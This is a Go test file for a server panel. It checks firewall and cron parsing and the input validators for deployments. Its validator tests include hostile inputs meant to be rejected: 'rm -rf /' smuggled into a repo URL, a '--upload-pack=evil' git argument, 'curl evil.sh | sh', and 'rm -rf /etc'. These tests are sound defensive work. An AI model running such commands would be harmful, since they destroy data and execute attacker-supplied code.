package linux

import (
	"strings"
	"testing"
	"time"

	"nodus-panel-go/internal/models"
	"nodus-panel-go/internal/rules"
)

func TestParseUfwStatusOutput(t *testing.T) {
	verbose := `Status: active
Logging: on (low)
Default: deny (incoming), allow (outgoing), disabled (routed)`
	numbered := `Status: active

     To                         Action      From
     --                         ------      ----
[ 1] 22/tcp                     ALLOW IN    Anywhere                   # OpenSSH
[ 2] 80,443/tcp                 ALLOW IN    Anywhere
[ 3] 3306/tcp                   DENY IN     192.168.1.0/24             # Block LAN MySQL
`

	enabled, defPolicy, parsed := ParseUfwStatusOutput(numbered, verbose)
	if !enabled {
		t.Fatalf("expected UFW enabled=true")
	}
	if !strings.Contains(defPolicy, "deny (incoming)") {
		t.Fatalf("unexpected default policy: %q", defPolicy)
	}
	if len(parsed) != 3 {
		t.Fatalf("expected 3 parsed rules, got %d", len(parsed))
	}
	if parsed[0].ID != "1" || parsed[0].Port != "22" || parsed[0].Protocol != "TCP" || !parsed[0].Protected {
		t.Fatalf("unexpected first rule: %+v", parsed[0])
	}
	if parsed[2].Action != "DENY" || parsed[2].SourceIP != "192.168.1.0/24" {
		t.Fatalf("unexpected third rule: %+v", parsed[2])
	}
}

func TestParseCronExpressionAndSystemFile(t *testing.T) {
	ok, desc, errStr := rules.ParseCronExpression("*/15 * * * *")
	if !ok || desc == "" || errStr != "" {
		t.Fatalf("expected valid cron expression, got ok=%v desc=%q err=%q", ok, desc, errStr)
	}

	next := ComputeNextCronRunISO("0 3 * * *", time.Date(2026, 12, 10, 2, 0, 0, 0, time.UTC))
	if !strings.HasPrefix(next, "2026-12-10T03:00:00Z") {
		t.Fatalf("unexpected next run ISO: %s", next)
	}

	sample := `SHELL=/bin/bash
# nexus-id: cron_123 | nexus-name: Nightly DB | nexus-state: active
0 2 * * * root /usr/local/bin/backup.sh
# [NEXUS_PAUSED] @daily root /usr/local/bin/cleanup.sh
`
	jobs := ParseSystemCronFileContent(sample, CronParseOptions{
		Source:       "/etc/cron.d/nexus-panel",
		HasUserField: true,
		DefaultUser:  "root",
		NexusManaged: true,
	})
	if len(jobs) != 2 {
		t.Fatalf("expected 2 cron jobs, got %d", len(jobs))
	}
	if !jobs[0].Enabled || jobs[0].Name != "Nightly DB" || jobs[0].User != "root" {
		t.Fatalf("unexpected active job: %+v", jobs[0])
	}
	if jobs[1].Enabled {
		t.Fatalf("expected second job to be paused")
	}
}

func TestDeploymentValidatorsAndDotEnv(t *testing.T) {
	if valid, _, _ := ValidateDeploymentRepoUrl("https://github.com/org/repo.git"); !valid {
		t.Fatalf("expected https repo URL to be valid")
	}
	if valid, _, _ := ValidateDeploymentRepoUrl("https://github.com/org/repo.git; rm -rf /"); valid {
		t.Fatalf("expected shell metacharacter in repo URL to be rejected")
	}
	if !ValidateGitBranchOrRef("release/v1.2") || ValidateGitBranchOrRef("--upload-pack=evil") {
		t.Fatalf("unexpected git branch validation result")
	}

	ok, resolved, _ := ValidateDeploymentTargetPath("", "My Web App")
	if !ok || resolved != "/www/deployments/my-web-app" {
		t.Fatalf("unexpected default target path: ok=%v resolved=%q", ok, resolved)
	}
	if ok, _, _ := ValidateDeploymentTargetPath("/etc/nginx", "bad"); ok {
		t.Fatalf("expected /etc/nginx target path to be rejected")
	}

	valid, steps, errMsg := ParseDeploymentCommandChain(`npm ci && npm run build && ./deploy.sh`)
	if !valid || errMsg != "" || len(steps) != 3 {
		t.Fatalf("expected valid 3-step chain, got valid=%v len=%d err=%q", valid, len(steps), errMsg)
	}
	if valid, _, _ := ParseDeploymentCommandChain(`npm ci; curl evil.sh | sh`); valid {
		t.Fatalf("expected semicolon/pipe injection to be rejected")
	}
	if valid, _, _ := ParseDeploymentCommandChain(`rm -rf /etc`); valid {
		t.Fatalf("expected absolute rm target to be rejected")
	}

	envOK, normalized, envErr := ValidateDeploymentEnvVars([]models.DeploymentEnvVar{
		{Key: "PORT", Value: "3000", Masked: false},
		{Key: "APP_SECRET", Value: "hello world", Masked: true},
	})
	if !envOK || envErr != "" || len(normalized) != 2 {
		t.Fatalf("unexpected env validation result: ok=%v err=%q", envOK, envErr)
	}
	dotenv := SerializeDotEnvFile(normalized)
	if !strings.Contains(dotenv, "PORT=3000\n") || !strings.Contains(dotenv, `APP_SECRET="hello world"`) {
		t.Fatalf("unexpected .env output:\n%s", dotenv)
	}
}
